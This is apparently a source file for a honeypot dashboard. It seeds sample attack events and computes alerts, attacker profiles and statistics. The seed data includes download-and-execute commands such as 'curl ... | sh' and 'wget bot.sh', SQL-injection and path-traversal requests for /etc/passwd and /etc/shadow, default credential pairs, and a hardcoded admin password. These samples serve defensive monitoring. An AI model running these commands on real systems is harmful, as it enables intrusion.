import crypto from 'crypto';
import bcrypt from 'bcryptjs';
import mongoose from 'mongoose';
import { EventModel, AlertModel, AttackerModel, UserModel } from './models.js';

function genId() {
  return crypto.randomBytes(12).toString('hex');
}

function buildSeedData() {
  const now = Date.now();
  const minsAgo = (m) => new Date(now - m * 60 * 1000).toISOString();

  const events = [
    {
      _id: genId(),
      srcIp: '192.168.56.20',
      srcPort: 51544,
      dstPort: 22,
      service: 'ssh',
      timestamp: minsAgo(4),
      credentials: [
        { username: 'root', password: 'password123' },
        { username: 'admin', password: 'admin' },
        { username: 'root', password: 'toor' },
        { username: 'ubuntu', password: 'ubuntu' },
        { username: 'root', password: '123456' },
        { username: 'pi', password: 'raspberry' },
        { username: 'test', password: 'test' },
        { username: 'root', password: 'qwerty' },
      ],
      commands: [],
      rules: ['R1', 'R5'],
      factors: { F: 0.8, S: 0.9, P: 0.7, B: 0.5 },
      score: 75,
      severity: 'High',
      acknowledged: false,
    },
    {
      _id: genId(),
      srcIp: '192.168.56.35',
      srcPort: 44812,
      dstPort: 23,
      service: 'telnet',
      timestamp: minsAgo(11),
      credentials: [{ username: 'root', password: 'xc3511' }],
      commands: ['cd /tmp; wget http://192.168.56.99/bot.sh; chmod +x bot.sh'],
      rules: ['R3', 'R5'],
      factors: { F: 0.9, S: 0.9, P: 0.7, B: 0.5 },
      score: 78,
      severity: 'High',
      acknowledged: false,
    },
    {
      _id: genId(),
      srcIp: '192.168.56.41',
      srcPort: 59002,
      dstPort: 21,
      service: 'ftp',
      timestamp: minsAgo(23),
      credentials: [{ username: 'anonymous', password: 'anonymous@' }],
      commands: ['USER anonymous', 'LIST', 'RETR /etc/passwd'],
      rules: ['R2'],
      factors: { F: 1.0, S: 0.6, P: 0.7, B: 0 },
      score: 62,
      severity: 'Medium',
      acknowledged: false,
    },
    {
      _id: genId(),
      srcIp: '192.168.56.52',
      srcPort: 50311,
      dstPort: 80,
      service: 'http',
      timestamp: minsAgo(37),
      credentials: [],
      commands: [],
      http: {
        method: 'POST',
        path: '/admin/login?id=1%20OR%201=1',
        headers: { 'user-agent': 'curl/8.5.0' },
        body: "user=admin' UNION SELECT * FROM users--",
      },
      rules: ['R4'],
      factors: { F: 0.4, S: 0.6, P: 0.4, B: 0 },
      score: 38,
      severity: 'Low',
      acknowledged: false,
    },
    {
      _id: genId(),
      srcIp: '192.168.56.60',
      srcPort: 41290,
      dstPort: 80,
      service: 'http',
      timestamp: minsAgo(55),
      credentials: [],
      commands: [],
      http: {
        method: 'GET',
        path: '/../../etc/shadow',
        headers: { 'user-agent': 'Mozilla/5.0' },
        body: '',
      },
      rules: ['R4', 'R5'],
      factors: { F: 0.5, S: 0.6, P: 0.4, B: 1.0 },
      score: 61,
      severity: 'Medium',
      acknowledged: false,
    },
    {
      _id: genId(),
      srcIp: '192.168.56.77',
      srcPort: 60114,
      dstPort: 80,
      service: 'http',
      timestamp: minsAgo(80),
      credentials: [],
      commands: [],
      http: {
        method: 'GET',
        path: '/',
        headers: { 'user-agent': 'Mozilla/5.0' },
        body: '',
      },
      rules: [],
      factors: { F: 0.1, S: 0.2, P: 0.4, B: 0 },
      score: 17,
      severity: 'Low',
      acknowledged: false,
    },
    {
      _id: genId(),
      srcIp: '192.168.56.20',
      srcPort: 51520,
      dstPort: 22,
      service: 'ssh',
      timestamp: minsAgo(110),
      credentials: [{ username: 'root', password: '1234' }],
      commands: ['uname -a', 'curl -s http://192.168.56.99/dropper | sh'],
      rules: ['R3', 'R5'],
      factors: { F: 0.7, S: 0.9, P: 0.7, B: 0.5 },
      score: 72,
      severity: 'High',
      acknowledged: true,
    },
  ];

  const alerts = [
    {
      _id: genId(),
      srcIp: '192.168.56.20',
      service: 'ssh',
      score: 75,
      severity: 'High',
      rules: ['R1', 'R5'],
      eventIds: [events[0]._id],
      eventCount: 1,
      acknowledged: false,
      acknowledgedBy: null,
      acknowledgedAt: null,
      lastTriggeredAt: events[0].timestamp,
      createdAt: events[0].timestamp,
    },
    {
      _id: genId(),
      srcIp: '192.168.56.35',
      service: 'telnet',
      score: 78,
      severity: 'High',
      rules: ['R3', 'R5'],
      eventIds: [events[1]._id],
      eventCount: 1,
      acknowledged: false,
      acknowledgedBy: null,
      acknowledgedAt: null,
      lastTriggeredAt: events[1].timestamp,
      createdAt: events[1].timestamp,
    },
    {
      _id: genId(),
      srcIp: '192.168.56.20',
      service: 'ssh',
      score: 72,
      severity: 'High',
      rules: ['R3', 'R5'],
      eventIds: [events[6]._id],
      eventCount: 1,
      acknowledged: true,
      acknowledgedBy: 'admin@honeytrack.lab',
      acknowledgedAt: minsAgo(95),
      lastTriggeredAt: events[6].timestamp,
      createdAt: events[6].timestamp,
    },
  ];

  const attackers = [
    {
      _id: genId(),
      srcIp: '192.168.56.20',
      firstSeen: minsAgo(110),
      lastSeen: minsAgo(4),
      totalEvents: 5,
      highestScore: 75,
      servicesTargeted: ['ssh'],
      rulesTriggered: ['R1', 'R3', 'R5'],
    },
    {
      _id: genId(),
      srcIp: '192.168.56.35',
      firstSeen: minsAgo(60),
      lastSeen: minsAgo(11),
      totalEvents: 4,
      highestScore: 78,
      servicesTargeted: ['telnet'],
      rulesTriggered: ['R3', 'R5'],
    },
    {
      _id: genId(),
      srcIp: '192.168.56.41',
      firstSeen: minsAgo(23),
      lastSeen: minsAgo(23),
      totalEvents: 1,
      highestScore: 62,
      servicesTargeted: ['ftp'],
      rulesTriggered: ['R2'],
    },
    {
      _id: genId(),
      srcIp: '192.168.56.52',
      firstSeen: minsAgo(37),
      lastSeen: minsAgo(37),
      totalEvents: 1,
      highestScore: 38,
      servicesTargeted: ['http'],
      rulesTriggered: ['R4'],
    },
    {
      _id: genId(),
      srcIp: '192.168.56.60',
      firstSeen: minsAgo(180),
      lastSeen: minsAgo(55),
      totalEvents: 6,
      highestScore: 61,
      servicesTargeted: ['http'],
      rulesTriggered: ['R4', 'R5'],
    },
    {
      _id: genId(),
      srcIp: '192.168.56.77',
      firstSeen: minsAgo(80),
      lastSeen: minsAgo(80),
      totalEvents: 1,
      highestScore: 17,
      servicesTargeted: ['http'],
      rulesTriggered: [],
    },
  ];

  return { events, alerts, attackers };
}

export async function createStore({ mongoUri = '', seed = true } = {}) {
  let useMongo = false;

  if (mongoUri) {
    try {
      await mongoose.connect(mongoUri, { serverSelectionTimeoutMS: 2500 });
      useMongo = true;
    } catch {
      useMongo = false;
    }
  }

  // In-memory state fallback
  const mem = seed ? buildSeedData() : { events: [], alerts: [], attackers: [] };
  const memUsers = [
    {
      _id: genId(),
      name: 'Lab Administrator',
      email: 'admin@honeytrack.lab',
      passwordHash: bcrypt.hashSync('HoneyTrack@2026', 10),
      role: 'admin',
    },
  ];

  if (useMongo) {
    const existingAdmin = await UserModel.findOne({ email: 'admin@honeytrack.lab' });
    if (!existingAdmin) {
      await UserModel.create({
        name: 'Lab Administrator',
        email: 'admin@honeytrack.lab',
        passwordHash: bcrypt.hashSync('HoneyTrack@2026', 10),
        role: 'admin',
      });
    }

    if (seed && (await EventModel.countDocuments()) === 0) {
      const seedData = buildSeedData();
      const idMap = new Map();
      const insertedEvents = await EventModel.insertMany(
        seedData.events.map(({ _id, ...rest }) => rest)
      );
      seedData.events.forEach((ev, idx) => {
        idMap.set(ev._id, String(insertedEvents[idx]._id));
      });

      await AlertModel.insertMany(
        seedData.alerts.map(({ _id, eventIds, ...rest }) => ({
          ...rest,
          eventIds: (eventIds || []).map((oldId) => idMap.get(oldId) || oldId),
        }))
      );

      await AttackerModel.insertMany(
        seedData.attackers.map(({ _id, ...rest }) => rest)
      );
    }
  }

  const TEN_MIN_MS = 10 * 60 * 1000;

  return {
    mode: useMongo ? 'mongodb' : 'memory',

    async findUserByEmail(email) {
      const normalized = email.toLowerCase();
      if (useMongo) {
        return UserModel.findOne({ email: normalized }).lean();
      }
      return memUsers.find((u) => u.email === normalized) || null;
    },

    async createUser({ name, email, passwordHash, role = 'analyst' }) {
      const normalized = email.toLowerCase();
      if (useMongo) {
        const doc = await UserModel.create({ name, email: normalized, passwordHash, role });
        return doc.toObject();
      }
      const user = { _id: genId(), name, email: normalized, passwordHash, role };
      memUsers.push(user);
      return user;
    },

    async insertEvent(eventInput, alertThreshold = 70) {
      const timestamp = eventInput.timestamp ? new Date(eventInput.timestamp).toISOString() : new Date().toISOString();
      const eventObj = {
        _id: genId(),
        ...eventInput,
        timestamp,
        acknowledged: Boolean(eventInput.acknowledged),
      };

      let savedEvent;
      if (useMongo) {
        const doc = await EventModel.create({ ...eventInput, timestamp: new Date(timestamp) });
        savedEvent = doc.toObject();
      } else {
        mem.events.unshift(eventObj);
        savedEvent = eventObj;
      }

      // Upsert attacker profile
      if (useMongo) {
        await AttackerModel.findOneAndUpdate(
          { srcIp: savedEvent.srcIp },
          {
            $setOnInsert: { firstSeen: savedEvent.timestamp },
            $set: { lastSeen: savedEvent.timestamp },
            $inc: { totalEvents: 1 },
            $max: { highestScore: savedEvent.score },
            $addToSet: {
              servicesTargeted: savedEvent.service,
              rulesTriggered: { $each: savedEvent.rules || [] },
            },
          },
          { upsert: true, new: true }
        );
      } else {
        let attacker = mem.attackers.find((a) => a.srcIp === savedEvent.srcIp);
        if (!attacker) {
          attacker = {
            _id: genId(),
            srcIp: savedEvent.srcIp,
            firstSeen: timestamp,
            lastSeen: timestamp,
            totalEvents: 1,
            highestScore: savedEvent.score,
            servicesTargeted: [savedEvent.service],
            rulesTriggered: [...(savedEvent.rules || [])],
          };
          mem.attackers.unshift(attacker);
        } else {
          attacker.lastSeen = timestamp;
          attacker.totalEvents += 1;
          attacker.highestScore = Math.max(attacker.highestScore, savedEvent.score);
          if (!attacker.servicesTargeted.includes(savedEvent.service)) {
            attacker.servicesTargeted.push(savedEvent.service);
          }
          for (const r of savedEvent.rules || []) {
            if (!attacker.rulesTriggered.includes(r)) attacker.rulesTriggered.push(r);
          }
        }
      }

      // Alert handling if T >= threshold (group within 10 minutes per IP)
      let alertRecord = null;
      let shouldSendEmail = false;

      if (savedEvent.score >= alertThreshold) {
        const cutoff = new Date(Date.now() - TEN_MIN_MS);
        if (useMongo) {
          const recentAlert = await AlertModel.findOne({
            srcIp: savedEvent.srcIp,
            acknowledged: false,
            lastTriggeredAt: { $gte: cutoff },
          });
          if (recentAlert) {
            recentAlert.eventIds.push(String(savedEvent._id));
            recentAlert.eventCount += 1;
            recentAlert.score = Math.max(recentAlert.score, savedEvent.score);
            recentAlert.lastTriggeredAt = new Date(timestamp);
            recentAlert.rules = Array.from(new Set([...recentAlert.rules, ...(savedEvent.rules || [])]));
            await recentAlert.save();
            alertRecord = recentAlert.toObject();
          } else {
            const created = await AlertModel.create({
              srcIp: savedEvent.srcIp,
              service: savedEvent.service,
              score: savedEvent.score,
              severity: 'High',
              rules: savedEvent.rules || [],
              eventIds: [String(savedEvent._id)],
              eventCount: 1,
              lastTriggeredAt: new Date(timestamp),
            });
            alertRecord = created.toObject();
            shouldSendEmail = true;
          }
        } else {
          const recentAlert = mem.alerts.find(
            (a) =>
              a.srcIp === savedEvent.srcIp &&
              !a.acknowledged &&
              new Date(a.lastTriggeredAt).getTime() >= cutoff.getTime()
          );
          if (recentAlert) {
            recentAlert.eventIds.push(savedEvent._id);
            recentAlert.eventCount += 1;
            recentAlert.score = Math.max(recentAlert.score, savedEvent.score);
            recentAlert.lastTriggeredAt = timestamp;
            recentAlert.rules = Array.from(new Set([...recentAlert.rules, ...(savedEvent.rules || [])]));
            alertRecord = recentAlert;
          } else {
            alertRecord = {
              _id: genId(),
              srcIp: savedEvent.srcIp,
              service: savedEvent.service,
              score: savedEvent.score,
              severity: 'High',
              rules: savedEvent.rules || [],
              eventIds: [savedEvent._id],
              eventCount: 1,
              acknowledged: false,
              acknowledgedBy: null,
              acknowledgedAt: null,
              lastTriggeredAt: timestamp,
              createdAt: timestamp,
            };
            mem.alerts.unshift(alertRecord);
            shouldSendEmail = true;
          }
        }
      }

      return { event: savedEvent, alert: alertRecord, shouldSendEmail };
    },

    async listEvents({ ip, service, severity, from, to, search, limit = 100 } = {}) {
      if (useMongo) {
        const query = {};
        if (ip) query.srcIp = ip;
        if (service) query.service = service;
        if (severity) query.severity = severity;
        if (from || to) {
          query.timestamp = {};
          if (from) query.timestamp.$gte = new Date(from);
          if (to) query.timestamp.$lte = new Date(to);
        }
        if (search) {
          query.$or = [
            { srcIp: { $regex: search, $options: 'i' } },
            { service: { $regex: search, $options: 'i' } },
            { rules: { $regex: search, $options: 'i' } },
          ];
        }
        return EventModel.find(query).sort({ timestamp: -1 }).limit(Number(limit)).lean();
      }

      return mem.events
        .filter((ev) => {
          if (ip && ev.srcIp !== ip) return false;
          if (service && ev.service !== service) return false;
          if (severity && ev.severity !== severity) return false;
          if (from && new Date(ev.timestamp) < new Date(from)) return false;
          if (to && new Date(ev.timestamp) > new Date(to)) return false;
          if (search) {
            const q = search.toLowerCase();
            const hay = `${ev.srcIp} ${ev.service} ${ev.severity} ${(ev.rules || []).join(' ')} ${(ev.commands || []).join(' ')}`.toLowerCase();
            if (!hay.includes(q)) return false;
          }
          return true;
        })
        .sort((a, b) => new Date(b.timestamp) - new Date(a.timestamp))
        .slice(0, Number(limit));
    },

    async getStats() {
      const allEvents = await this.listEvents({ limit: 500 });
      const allAlerts = await this.listAlerts();
      const allAttackers = await this.listAttackers();

      const uniqueIps = new Set(allEvents.map((e) => e.srcIp)).size;
      const openHighAlerts = allAlerts.filter((a) => !a.acknowledged).length;
      const avgScore = allEvents.length
        ? Math.round(allEvents.reduce((acc, e) => acc + e.score, 0) / allEvents.length)
        : 0;

      // Top targeted ports
      const portMap = new Map();
      for (const ev of allEvents) {
        const key = `${ev.service.toUpperCase()} (${ev.dstPort})`;
        portMap.set(key, (portMap.get(key) || 0) + 1);
      }
      const topPorts = Array.from(portMap.entries()).map(([name, count]) => ({ name, count }));

      // Attack type / rule distribution
      const ruleMap = new Map();
      for (const ev of allEvents) {
        if (!ev.rules || ev.rules.length === 0) {
          ruleMap.set('Benign / Probe', (ruleMap.get('Benign / Probe') || 0) + 1);
        } else {
          for (const r of ev.rules) {
            ruleMap.set(r, (ruleMap.get(r) || 0) + 1);
          }
        }
      }
      const attackDistribution = Array.from(ruleMap.entries()).map(([name, value]) => ({ name, value }));

      // Top source IPs
      const ipMap = new Map();
      for (const ev of allEvents) {
        const cur = ipMap.get(ev.srcIp) || { ip: ev.srcIp, count: 0, maxScore: 0 };
        cur.count += 1;
        cur.maxScore = Math.max(cur.maxScore, ev.score);
        ipMap.set(ev.srcIp, cur);
      }
      const topIps = Array.from(ipMap.values())
        .sort((a, b) => b.count - a.count)
        .slice(0, 6);

      // Events over time (bucketed by 15-min intervals or hour)
      const timeBuckets = new Map();
      for (const ev of [...allEvents].reverse()) {
        const d = new Date(ev.timestamp);
        const label = `${String(d.getHours()).padStart(2, '0')}:${String(Math.floor(d.getMinutes() / 15) * 15).padStart(2, '0')}`;
        const cur = timeBuckets.get(label) || { time: label, events: 0, high: 0 };
        cur.events += 1;
        if (ev.severity === 'High') cur.high += 1;
        timeBuckets.set(label, cur);
      }
      const eventsOverTime = Array.from(timeBuckets.values());

      return {
        summary: {
          totalEvents: allEvents.length,
          uniqueIps,
          openHighAlerts,
          totalAttackers: allAttackers.length,
          avgScore,
        },
        topPorts,
        attackDistribution,
        topIps,
        eventsOverTime,
      };
    },

    async listAlerts() {
      if (useMongo) {
        return AlertModel.find({}).sort({ lastTriggeredAt: -1 }).lean();
      }
      return [...mem.alerts].sort((a, b) => new Date(b.lastTriggeredAt) - new Date(a.lastTriggeredAt));
    },

    async acknowledgeAlert(id, userEmail) {
      const now = new Date().toISOString();
      if (useMongo) {
        return AlertModel.findByIdAndUpdate(
          id,
          { acknowledged: true, acknowledgedBy: userEmail, acknowledgedAt: new Date(now) },
          { new: true }
        ).lean();
      }
      const found = mem.alerts.find((a) => a._id === id);
      if (!found) return null;
      found.acknowledged = true;
      found.acknowledgedBy = userEmail;
      found.acknowledgedAt = now;
      return found;
    },

    async listAttackers() {
      if (useMongo) {
        return AttackerModel.find({}).sort({ highestScore: -1, lastSeen: -1 }).lean();
      }
      return [...mem.attackers].sort((a, b) => b.highestScore - a.highestScore);
    },

    async getAttackerSessionCount(ip) {
      if (useMongo) {
        const a = await AttackerModel.findOne({ srcIp: ip }).lean();
        return a ? a.totalEvents : 0;
      }
      const a = mem.attackers.find((x) => x.srcIp === ip);
      return a ? a.totalEvents : 0;
    },

    async getRecentEventsForIp(ip, windowMs = 60_000) {
      const cutoff = Date.now() - windowMs;
      const events = await this.listEvents({ ip, limit: 50 });
      return events.filter((e) => new Date(e.timestamp).getTime() >= cutoff);
    },
  };
}
